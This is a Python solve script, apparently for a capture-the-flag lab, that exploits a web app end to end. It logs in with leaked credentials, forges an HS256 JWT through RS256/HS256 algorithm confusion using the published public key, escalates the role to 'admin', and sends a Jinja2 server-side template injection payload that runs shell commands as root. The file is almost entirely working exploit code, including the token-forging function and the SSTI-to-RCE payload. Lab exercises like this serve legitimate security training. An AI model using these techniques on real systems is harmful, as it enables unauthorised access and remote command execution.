#!/usr/bin/env python3
"""
Operation Chimera — Ops Console (vLAB)
Target: http://<TARGET_IP>/

Chain:
1. Log in with leaked creds analyst/analyst -> get an RS256 JWT session
   cookie {"sub":"analyst","role":"analyst"}.
2. The app publishes its RSA public key at /pubkey.pem "for client-side
   verification". JWT alg-confusion: re-sign the token as HS256 using the
   raw PEM bytes as the HMAC secret. If the server's verify() call is
   handed that same public key object for both RS256 and HS256 branches
   (a common PyJWT/python-jose misuse), it accepts the forged signature.
3. role=administrator gets rejected (403) by a role check further down
   the chain — but role=admin (the string the backend actually checks
   for diagnostics) sails through and unlocks the "Administrator
   Console": a Jinja2 template renderer ("diagnostics") fed straight
   from user input -> SSTI.
4. SSTI -> RCE via self.__init__.__globals__.__builtins__ -> os.popen(),
   running as root. Read /root/flag.txt.

Usage: python3 solve.py <target_ip_or_url>
"""
import sys
import json
import base64
import hmac
import hashlib
import requests


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge_hs256(payload: dict, hmac_key: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url(json.dumps(header, separators=(", ", ": ")).encode())
    payload_b64 = b64url(json.dumps(payload, separators=(", ", ": ")).encode())
    signing_input = header_b64 + b"." + payload_b64
    sig = hmac.new(hmac_key, signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + b64url(sig)).decode()


def ssti_rce(base: str, cookie: str, cmd: str) -> str:
    payload = (
        "{{ self.__init__.__globals__.__builtins__"
        f".__import__('os').popen({cmd!r}).read() }}}}"
    )
    r = requests.post(
        f"{base}/console",
        cookies={"session": cookie},
        data={"diag": payload},
        timeout=30,
    )
    body = r.text
    marker = "<h3>Diagnostic output</h3><pre>"
    if marker in body:
        return body.split(marker, 1)[1].rsplit("</pre>", 1)[0]
    return body


def main():
    target_ip = sys.argv[1] if len(sys.argv) > 1 else "172.17.2.19"
    base = target_ip if target_ip.startswith("http") else f"http://{target_ip}"

    s = requests.Session()

    # Step 1: leaked creds -> analyst session
    s.post(f"{base}/login", data={"username": "analyst", "password": "analyst"}, timeout=15)
    base_cookie = s.cookies.get("session")
    print(f"[+] analyst cookie: {base_cookie}")

    # Step 2: pull the published RSA public key, use raw bytes as HMAC secret
    pem = requests.get(f"{base}/pubkey.pem", timeout=15).content
    print(f"[+] fetched /pubkey.pem ({len(pem)} bytes)")

    # Step 3: alg confusion — role=admin is what the diagnostics gate checks
    forged = forge_hs256({"sub": "analyst", "role": "admin"}, pem)
    print(f"[+] forged HS256 token (role=admin): {forged}")

    r = requests.get(f"{base}/console", cookies={"session": forged}, timeout=30)
    if "Administrator Console" not in r.text:
        print("[-] forged token did not unlock admin console:")
        print(r.text)
        sys.exit(1)
    print("[+] escalated to Administrator Console (SSTI diagnostics renderer found)")

    # Step 4: confirm SSTI, then RCE -> read the flag
    echo_check = ssti_rce(base, forged, "id")
    print(f"[+] RCE check (id): {echo_check.strip()}")

    flag = ssti_rce(base, forged, "cat /root/flag.txt")
    print(f"[+] FLAG: {flag.strip()}")


if __name__ == "__main__":
    main()
